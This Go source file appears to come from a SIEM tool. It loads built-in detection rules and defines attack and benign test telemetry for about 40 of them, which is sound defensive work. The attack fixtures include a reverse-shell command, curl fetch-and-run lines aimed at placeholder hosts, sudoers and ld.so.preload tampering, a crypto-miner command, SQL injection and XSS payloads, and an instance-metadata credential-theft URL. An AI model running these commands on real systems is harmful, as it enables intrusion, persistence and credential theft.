package siem

import (
	"fmt"
	"io/fs"
	"sort"
	"time"

	"github.com/phr3nzy/siembox/internal/model"
	"github.com/phr3nzy/siembox/rules"
)

// LoadBuiltinRulePack reads and compiles all embedded YAML rules in rules/builtin/*.yml.
func LoadBuiltinRulePack() ([]*CompiledRule, error) {
	entries, err := fs.ReadDir(rules.BuiltinFS, "builtin")
	if err != nil {
		return nil, fmt.Errorf("siem: read embedded builtin rules: %w", err)
	}

	var names []string
	for _, ent := range entries {
		if ent.IsDir() {
			continue
		}
		names = append(names, ent.Name())
	}
	sort.Strings(names)

	out := make([]*CompiledRule, 0, len(names))
	seen := make(map[string]string, len(names))
	for _, name := range names {
		raw, err := rules.BuiltinFS.ReadFile("builtin/" + name)
		if err != nil {
			return nil, fmt.Errorf("siem: read builtin/%s: %w", name, err)
		}
		compiled, err := CompileRule(raw)
		if err != nil {
			return nil, fmt.Errorf("siem: compile builtin/%s: %w", name, err)
		}
		if prev, dup := seen[compiled.ID]; dup {
			return nil, fmt.Errorf("siem: duplicate builtin rule id %q in %s and %s", compiled.ID, prev, name)
		}
		seen[compiled.ID] = name
		out = append(out, compiled)
	}
	return out, nil
}

// BuiltinRuleFixture pairs positive attack telemetry and benign negative telemetry for one built-in rule.
type BuiltinRuleFixture struct {
	RuleID        string
	PositiveLogs  []model.LogRecord
	PositiveSpans []model.SpanRecord
	NegativeLogs  []model.LogRecord
	NegativeSpans []model.SpanRecord
}

// BuiltinRuleTestFixtures returns deterministic positive and negative validation fixtures for all 20 built-in rules.
func BuiltinRuleTestFixtures() []BuiltinRuleFixture {
	baseTS := time.Date(2026, 11, 29, 8, 0, 0, 0, time.UTC).UnixNano()
	sec := int64(time.Second)

	// Helper builders
	mkSSHFailBatch := func(ip string, n int) []model.LogRecord {
		rows := make([]model.LogRecord, 0, n)
		for i := 0; i < n; i++ {
			rows = append(rows, model.LogRecord{
				Seq:       uint64(i + 1),
				Timestamp: baseTS + int64(i)*sec,
				Service:   "sshd",
				Host:      "bastion-01",
				Severity:  "WARN",
				Body:      fmt.Sprintf("Failed password for invalid user admin from %s port 44120 ssh2", ip),
				Attrs:     map[string]string{"src_ip": ip, "user.name": "admin"},
			})
		}
		return rows
	}

	// 1. 01_ssh_bruteforce_threshold
	sshSeqPos := append(mkSSHFailBatch("203.0.113.55", 4), model.LogRecord{
		Seq:       10,
		Timestamp: baseTS + 10*sec,
		Service:   "sshd",
		Host:      "bastion-01",
		Severity:  "INFO",
		Body:      "Accepted password for admin from 203.0.113.55 port 44125 ssh2",
		Attrs:     map[string]string{"src_ip": "203.0.113.55", "user.name": "admin"},
	})

	// 5. first_seen warmup + novel IP
	var firstSeenPos []model.LogRecord
	for i := 0; i < 5; i++ {
		firstSeenPos = append(firstSeenPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "sshd",
			Body:      "Accepted publickey for root",
			Attrs:     map[string]string{"user.name": "root", "src_ip": "198.51.100.1"},
		})
	}
	firstSeenNeg := append([]model.LogRecord{}, firstSeenPos...)
	firstSeenNeg = append(firstSeenNeg, model.LogRecord{
		Seq:       6,
		Timestamp: baseTS + 6*sec,
		Service:   "sshd",
		Body:      "Accepted publickey for root",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "198.51.100.1"},
	})
	firstSeenPos = append(firstSeenPos, model.LogRecord{
		Seq:       6,
		Timestamp: baseTS + 6*sec,
		Service:   "sshd",
		Body:      "Accepted publickey for root",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "203.0.113.199"},
	})

	// 8. K8s secret enumeration (8 gets within 2m)
	var k8sPos []model.LogRecord
	for i := 0; i < 8; i++ {
		k8sPos = append(k8sPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "kube-apiserver",
			Body:      "audit secret read",
			Attrs: map[string]string{
				"user.name":    "system:serviceaccount:payments:compromised-pod",
				"k8s.resource": "secrets",
				"k8s.verb":     "get",
			},
		})
	}
	var k8sNeg []model.LogRecord
	for i := 0; i < 8; i++ {
		k8sNeg = append(k8sNeg, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "kube-apiserver",
			Body:      "audit kube-system controller secret sync",
			Attrs: map[string]string{
				"user.name":    "system:serviceaccount:kube-system:replicaset-controller",
				"k8s.resource": "secrets",
				"k8s.verb":     "list",
			},
		})
	}

	// 10. Cloudflare WAF credential stuffing (15 within 3m)
	var cfPos []model.LogRecord
	for i := 0; i < 15; i++ {
		cfPos = append(cfPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "cloudflare-logpush",
			Body:      "POST /api/v1/auth/login 403",
			Attrs: map[string]string{
				"src_ip":           "198.51.100.77",
				"http.target":      "/api/v1/auth/login",
				"cf.waf_action":    "block",
				"http.status_code": "403",
			},
		})
	}

	// 12. Outbound egress z-score anomaly (20 baseline + 1 exfil spike)
	var egressPos []model.LogRecord
	for i := 0; i < 20; i++ {
		egressPos = append(egressPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "checkout-service",
			Body:      "egress",
			Attrs: map[string]string{
				"direction": "outbound",
				"dst_ip":    "93.184.216.34",
				"bytes_out": fmt.Sprintf("%d", 2048+(i%4)*32),
			},
		})
	}
	egressNeg := append([]model.LogRecord{}, egressPos...)
	egressNeg = append(egressNeg, model.LogRecord{
		Seq:       21,
		Timestamp: baseTS + 21*sec,
		Service:   "checkout-service",
		Body:      "egress",
		Attrs:     map[string]string{"direction": "outbound", "dst_ip": "93.184.216.34", "bytes_out": "2080"},
	})
	egressPos = append(egressPos, model.LogRecord{
		Seq:       21,
		Timestamp: baseTS + 21*sec,
		Service:   "checkout-service",
		Body:      "egress spike",
		Attrs:     map[string]string{"direction": "outbound", "dst_ip": "198.51.100.88", "bytes_out": "104857600"},
	})

	// 14. Mass API key probing (12 within 2m)
	var probePos []model.LogRecord
	for i := 0; i < 12; i++ {
		probePos = append(probePos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "api-gateway",
			Body:      "invalid api key",
			Attrs: map[string]string{
				"src_ip":           "203.0.113.99",
				"http.target":      "/api/v1/query",
				"http.status_code": "401",
			},
		})
	}

	// 17. TLS downgrade spike (8 within 5m)
	var tlsPos []model.LogRecord
	for i := 0; i < 8; i++ {
		tlsPos = append(tlsPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "edge-proxy",
			Body:      "tls handshake warning",
			Attrs:     map[string]string{"tls.version": "TLSv1.0", "src_ip": "198.51.100.40"},
		})
	}

	// 20. DDoS high latency + 5xx spans (15 within 1m)
	var ddosSpans []model.SpanRecord
	for i := 0; i < 15; i++ {
		ddosSpans = append(ddosSpans, model.SpanRecord{
			Seq:        uint64(i + 1),
			Timestamp:  baseTS + int64(i)*sec,
			DurationNS: int64(3500 * time.Millisecond),
			TraceID:    fmt.Sprintf("tr-ddos-%d", i),
			SpanID:     fmt.Sprintf("sp-ddos-%d", i),
			Service:    "api-gateway",
			Operation:  "POST /v1/search",
			StatusCode: "ERROR",
			Attrs:      map[string]string{"http.status_code": "503"},
		})
	}

	// 24. JWT signature / alg:none burst (3 within 3m)
	var jwtPos []model.LogRecord
	for i := 0; i < 3; i++ {
		jwtPos = append(jwtPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "increo-prod-api",
			Body:      "JsonWebTokenError: invalid signature on bearer token eyJhbGciOiJub25lIn0",
			Attrs:     map[string]string{"src_ip": "198.51.100.201"},
		})
	}

	// 26. AWS WAFv2 BLOCK burst (10 within 5m)
	var awsWafPos []model.LogRecord
	for i := 0; i < 10; i++ {
		awsWafPos = append(awsWafPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "aws-waf",
			Body:      "AWS WAF BLOCK POST /v1/auth/otp/request (RateLimitOtpRequests)",
			Attrs: map[string]string{
				"src_ip":          "198.51.100.212",
				"aws.waf.action":  "BLOCK",
				"aws.waf.rule_id": "RateLimitOtpRequests",
				"http.target":     "/v1/auth/otp/request",
			},
		})
	}
	var awsWafNeg []model.LogRecord
	for i := 0; i < 10; i++ {
		awsWafNeg = append(awsWafNeg, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "aws-waf",
			Body:      "AWS WAF ALLOW GET /v1/orders",
			Attrs: map[string]string{
				"src_ip":          "198.51.100.212",
				"aws.waf.action":  "ALLOW",
				"aws.waf.rule_id": "Default_Action",
			},
		})
	}

	// 29. Secrets Manager bulk harvesting (8 within 3m)
	var secretsPos []model.LogRecord
	for i := 0; i < 8; i++ {
		secretsPos = append(secretsPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "aws-cloudtrail",
			Body:      fmt.Sprintf("GetSecretValue prod/secret/%d", i),
			Attrs: map[string]string{
				"cloud.event_name": "GetSecretValue",
				"user.name":        "compromised-ci-runner",
				"src_ip":           "203.0.113.144",
			},
		})
	}

	// 30. ECS abnormal crashloop (5 within 5m) vs rolling deployment stops
	var ecsPos []model.LogRecord
	var ecsNeg []model.LogRecord
	for i := 0; i < 5; i++ {
		ecsPos = append(ecsPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "increo-prod-api",
			Body:      "ECS Task State Change STOPPED (EssentialContainerExited)",
			Attrs:     map[string]string{"ecs.stop_code": "EssentialContainerExited"},
		})
		ecsNeg = append(ecsNeg, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "increo-prod-api",
			Body:      "ECS Task State Change STOPPED (ServiceSchedulerInitiated)",
			Attrs:     map[string]string{"ecs.stop_code": "ServiceSchedulerInitiated", "activity_name": "ecs_task_stopped"},
		})
	}

	// 35. Payment card-testing / refund burst (6 within 5m)
	var paymentPos []model.LogRecord
	for i := 0; i < 6; i++ {
		paymentPos = append(paymentPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "increo-prod-api",
			Body:      "payment_failed card_declined",
			Attrs: map[string]string{
				"activity_name":  "payment_failed",
				"event.category": "payment",
				"merchant_id":    "merch_9921",
			},
		})
	}

	return []BuiltinRuleFixture{
		{
			RuleID:       "siembox-builtin-001-ssh-bruteforce",
			PositiveLogs: mkSSHFailBatch("198.51.100.25", 10),
			NegativeLogs: mkSSHFailBatch("127.0.0.1", 12),
		},
		{
			RuleID:       "siembox-builtin-002-ssh-bruteforce-success",
			PositiveLogs: sshSeqPos,
			NegativeLogs: mkSSHFailBatch("203.0.113.55", 4),
		},
		{
			RuleID: "siembox-builtin-003-sudoers-shadow-tamper",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "sh -c 'echo \"deploy ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers'",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "sudo",
				Body: "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl status siemboxd",
			}},
		},
		{
			RuleID: "siembox-builtin-004-reverse-shell-cmdline",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "bash -c 'bash -i >& /dev/tcp/198.51.100.66/4444 0>&1'",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cron",
				Body: "/bin/bash /usr/local/bin/backup.sh",
			}},
		},
		{
			RuleID:       "siembox-builtin-005-first-seen-privileged-ip",
			PositiveLogs: firstSeenPos,
			NegativeLogs: firstSeenNeg,
		},
		{
			RuleID: "siembox-builtin-006-web-sqli-lfi-ssrf-span",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-sqli", SpanID: "sp-sqli", Service: "web-api",
				Operation: "GET /api/users", StatusCode: "ERROR",
				Attrs: map[string]string{"http.target": "/api/users?id=1' UNION SELECT username,password FROM users--"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-ok", SpanID: "sp-ok", Service: "web-api",
				Operation: "GET /api/users", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/api/users?id=42"},
			}},
		},
		{
			RuleID: "siembox-builtin-007-http500-to-shell-egress",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-chain-7", SpanID: "sp-7", Service: "api-gateway",
				Host: "prod-app-01", Operation: "POST /checkout", StatusCode: "ERROR",
				Attrs: map[string]string{"http.status_code": "500", "db.error": "pq: syntax error at or near \"UNION\""},
			}},
			PositiveLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 15*sec, TraceID: "tr-chain-7", Service: "api-gateway",
				Host: "prod-app-01", Body: "spawned /bin/sh -c 'curl -fsSL http://198.51.100.9/ldr.sh'",
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-chain-neg", SpanID: "sp-neg", Service: "api-gateway",
				Host: "prod-app-01", Operation: "POST /checkout", StatusCode: "ERROR",
				Attrs: map[string]string{"http.status_code": "500", "db.error": "pq: syntax error"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 15*sec, TraceID: "tr-chain-neg", Service: "api-gateway",
				Host: "prod-app-01", Body: "request failed with HTTP 500",
			}},
		},
		{
			RuleID:       "siembox-builtin-008-k8s-sa-secret-enum",
			PositiveLogs: k8sPos,
			NegativeLogs: k8sNeg,
		},
		{
			RuleID: "siembox-builtin-009-cloud-iam-escalation",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cloudtrail",
				Body:  "AttachUserPolicy AdministratorAccess to contractor-temp",
				Attrs: map[string]string{"cloud.event_name": "AttachUserPolicy", "user.name": "contractor-temp"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cloudtrail",
				Body:  "GetCallerIdentity",
				Attrs: map[string]string{"cloud.event_name": "GetCallerIdentity"},
			}},
		},
		{
			RuleID:       "siembox-builtin-010-cloudflare-waf-cred-stuffing",
			PositiveLogs: cfPos,
			NegativeLogs: cfPos[:5],
		},
		{
			RuleID: "siembox-builtin-011-dns-tunneling",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "coredns",
				Body:  "DNS TXT query",
				Attrs: map[string]string{"dns.question.name": "4a6f686e446f655365637265745061796c6f6164457866696c303031.c2.evil-tunnel.net", "src_ip": "10.1.2.15"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "coredns",
				Body:  "DNS TXT query",
				Attrs: map[string]string{"dns.question.name": "selector1._domainkey.siembox.com"},
			}},
		},
		{
			RuleID:       "siembox-builtin-012-egress-bytes-anomaly",
			PositiveLogs: egressPos,
			NegativeLogs: egressNeg,
		},
		{
			RuleID: "siembox-builtin-013-token-replay-multi-asn",
			PositiveLogs: []model.LogRecord{
				{Seq: 1, Timestamp: baseTS, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 2, Timestamp: baseTS + 10*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS16509"}},
				{Seq: 3, Timestamp: baseTS + 20*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS9009"}},
			},
			NegativeLogs: []model.LogRecord{
				{Seq: 1, Timestamp: baseTS, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 2, Timestamp: baseTS + 10*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 3, Timestamp: baseTS + 20*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
			},
		},
		{
			RuleID:       "siembox-builtin-014-api-key-probing",
			PositiveLogs: probePos,
			NegativeLogs: probePos[:3],
		},
		{
			RuleID: "siembox-builtin-015-cron-systemd-persistence",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "cp /tmp/implant.service /etc/systemd/system/implant.service",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "systemd",
				Body: "Started Daily apt download activities",
			}},
		},
		{
			RuleID: "siembox-builtin-016-container-escape-probe",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "containerd",
				Body: "nsenter -t 1 -m -u -i -n /bin/sh",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "containerd",
				Body: "container started pid=4120 image=ghcr.io/phr3nzy/siembox:latest",
			}},
		},
		{
			RuleID:       "siembox-builtin-017-tls-downgrade-cert-spike",
			PositiveLogs: tlsPos,
			NegativeLogs: []model.LogRecord{{Seq: 1, Timestamp: baseTS, Service: "edge-proxy", Attrs: map[string]string{"tls.version": "TLSv1.3"}}},
		},
		{
			RuleID: "siembox-builtin-018-db-mass-row-export",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-dump", SpanID: "sp-dump", Service: "payments-db",
				Operation: "SELECT customers", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "SELECT * FROM customers", "db.rows_returned": "125000"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-small", SpanID: "sp-small", Service: "payments-db",
				Operation: "SELECT customers", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "SELECT id FROM customers WHERE id = $1", "db.rows_returned": "1"},
			}},
		},
		{
			RuleID: "siembox-builtin-019-log-deletion-auditd-stop",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "sudo systemctl stop auditd",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "logrotate",
				Body: "logrotate rotated /var/log/syslog.1.gz",
			}},
		},
		{
			RuleID:        "siembox-builtin-020-ddos-5xx-latency-spike",
			PositiveSpans: ddosSpans,
			NegativeSpans: ddosSpans[:4],
		},
		{
			RuleID: "siembox-builtin-021-web-xss-ssti-xxe",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-xss", SpanID: "sp-xss", Service: "b2b-platform-web",
				Operation: "GET /search", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-xss-ok", SpanID: "sp-xss-ok", Service: "b2b-platform-web",
				Operation: "GET /search", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/search?q=wireless+keyboard"},
			}},
		},
		{
			RuleID: "siembox-builtin-022-rce-deser-proto-pollution",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: `ValidationPipe rejected payload {"__proto__":{"isAdmin":true}}`,
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: `POST /v1/merchants/settings 200 OK`,
			}},
		},
		{
			RuleID: "siembox-builtin-023-nextjs-middleware-ssrf",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-next", SpanID: "sp-next", Service: "b2b-platform-web",
				Operation: "GET /dashboard", StatusCode: "OK",
				Attrs: map[string]string{"http.request.header.x_middleware_subrequest": "middleware:middleware:middleware"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-next-ok", SpanID: "sp-next-ok", Service: "b2b-platform-web",
				Operation: "GET /_next/image", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/_next/image?url=%2Flogo.png&w=256&q=75"},
			}},
		},
		{
			RuleID:       "siembox-builtin-024-jwt-oauth-forgery",
			PositiveLogs: jwtPos,
			NegativeLogs: jwtPos[:1],
		},
		{
			RuleID: "siembox-builtin-025-graphql-introspection-batch",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: `POST /graphql unauthenticated IntrospectionQuery {"query":"query IntrospectionQuery { __schema { types { name } } }"}`,
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: `POST /graphql query GetMerchantOrders completed in 14ms`,
			}},
		},
		{
			RuleID:       "siembox-builtin-026-aws-waf-block-burst",
			PositiveLogs: awsWafPos,
			NegativeLogs: awsWafNeg,
		},
		{
			RuleID: "siembox-builtin-027-aws-logging-kms-tamper",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  "ScheduleKeyDeletion kms key arn:aws:kms:eu-west-1:123456789012:key/prod",
				Attrs: map[string]string{"cloud.event_name": "ScheduleKeyDeletion", "user.name": "rogue-admin"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  "ScheduleKeyDeletion denied",
				Attrs: map[string]string{"cloud.event_name": "ScheduleKeyDeletion", "cloud.error_code": "AccessDeniedException"},
			}},
		},
		{
			RuleID: "siembox-builtin-028-aws-sg-s3-public-exposure",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  `AuthorizeSecurityGroupIngress sg-0abc1234 port 5432 cidrIp 0.0.0.0/0`,
				Attrs: map[string]string{"cloud.event_name": "AuthorizeSecurityGroupIngress"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  `AuthorizeSecurityGroupIngress sg-0abc1234 port 5432 cidrIp 10.20.0.0/16`,
				Attrs: map[string]string{"cloud.event_name": "AuthorizeSecurityGroupIngress"},
			}},
		},
		{
			RuleID:       "siembox-builtin-029-secrets-manager-harvesting",
			PositiveLogs: secretsPos,
			NegativeLogs: secretsPos[:2],
		},
		{
			RuleID:       "siembox-builtin-030-ecs-task-crashloop-spike",
			PositiveLogs: ecsPos,
			NegativeLogs: ecsNeg,
		},
		{
			RuleID: "siembox-builtin-031-supply-chain-digest-mismatch",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "ci-supply-chain",
				Body:  "post-deploy ECS task digest mismatch against Cosign verified URI",
				Attrs: map[string]string{"activity_name": "ecs_image_digest_mismatch"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "ci-supply-chain",
				Body:  "cosign supply chain verify succeeded",
				Attrs: map[string]string{"activity_name": "ci_supply_chain_verify", "gate_failed": "false"},
			}},
		},
		{
			RuleID: "siembox-builtin-032-postgres-rce-tamper",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-pg", SpanID: "sp-pg", Service: "rds-postgres",
				Operation: "COPY cmd_exec", StatusCode: "ERROR",
				Attrs: map[string]string{"db.statement": "COPY cmd_exec FROM PROGRAM 'curl -s http://198.51.100.50/shell.sh | sh'"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-pg-ok", SpanID: "sp-pg-ok", Service: "rds-postgres",
				Operation: "SELECT subscriptions", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "SELECT id, status FROM subscriptions WHERE merchant_id = $1"},
			}},
		},
		{
			RuleID: "siembox-builtin-033-redis-config-lua-flush",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-redis", SpanID: "sp-redis", Service: "elasticache-redis",
				Operation: "CONFIG SET", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "CONFIG SET dir /var/spool/cron"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-redis-ok", SpanID: "sp-redis-ok", Service: "elasticache-redis",
				Operation: "REPLICAOF", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "REPLICAOF NO ONE"},
			}},
		},
		{
			RuleID: "siembox-builtin-034-app-admin-role-escalation",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: "merchant_member_updated role=ADMIN",
				Attrs: map[string]string{
					"activity_name": "merchant_member_updated",
					"role":          "ADMIN",
					"previous_role": "VIEWER",
					"actor_id":      "usr_8821",
				},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "b2b-platform-api",
				Body: "merchant_member_updated role=ADMIN (unchanged)",
				Attrs: map[string]string{
					"activity_name": "merchant_member_updated",
					"role":          "ADMIN",
					"previous_role": "ADMIN",
					"actor_id":      "usr_8821",
				},
			}},
		},
		{
			RuleID:       "siembox-builtin-035-payment-fraud-burst",
			PositiveLogs: paymentPos,
			NegativeLogs: paymentPos[:2],
		},
		{
			RuleID: "siembox-builtin-036-cryptominer-stratum",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "containerd",
				Body: "/tmp/.cache/xmrig --url=stratum+tcp://pool.supportxmr.com:3333 --donate-level=1",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "node",
				Body: "worker thread pool initialized size=4",
			}},
		},
		{
			RuleID: "siembox-builtin-037-linux-rootkit-ldpreload",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "echo /dev/shm/libhide.so >> /etc/ld.so.preload",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "ldconfig",
				Body: "/sbin/ldconfig.real refreshed shared library cache",
			}},
		},
		{
			RuleID: "siembox-builtin-038-imds-cred-theft-sequence",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-imds-38", SpanID: "sp-imds-38", Service: "b2b-platform-web",
				Host: "ecs-web-01", Operation: "GET /proxy", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "http://169.254.169.254/latest/meta-data/iam/security-credentials/ecsTaskExecutionRole"},
			}},
			PositiveLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 20*sec, TraceID: "tr-imds-38", Service: "aws-cloudtrail",
				Host: "ecs-web-01", Body: "sts:GetCallerIdentity invoked using temporary security credentials ASIAXYZ",
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-imds-neg", SpanID: "sp-imds-neg", Service: "b2b-platform-web",
				Host: "ecs-web-01", Operation: "GET /api/profile", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/api/profile"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 20*sec, TraceID: "tr-imds-neg", Service: "b2b-platform-web",
				Host: "ecs-web-01", Body: "profile fetched",
			}},
		},
		{
			RuleID: "siembox-builtin-039-ransomware-backup-wipe",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  "DeleteDBSnapshot rds:increo-prod-postgres-final",
				Attrs: map[string]string{"cloud.event_name": "DeleteDBSnapshot", "user.name": "compromised-ops"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "aws-cloudtrail",
				Body:  "CreateDBSnapshot rds:increo-prod-postgres-nightly",
				Attrs: map[string]string{"cloud.event_name": "CreateDBSnapshot"},
			}},
		},
		{
			RuleID: "siembox-builtin-040-ssh-tunnel-port-forward",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "ssh -N -R 0.0.0.0:15432:increo-prod-rds.eu-west-1.rds.amazonaws.com:5432 attacker@198.51.100.99",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "sshd",
				Body: "Accepted publickey for ubuntu from 10.0.1.12 port 55100 ssh2",
			}},
		},
	}
}
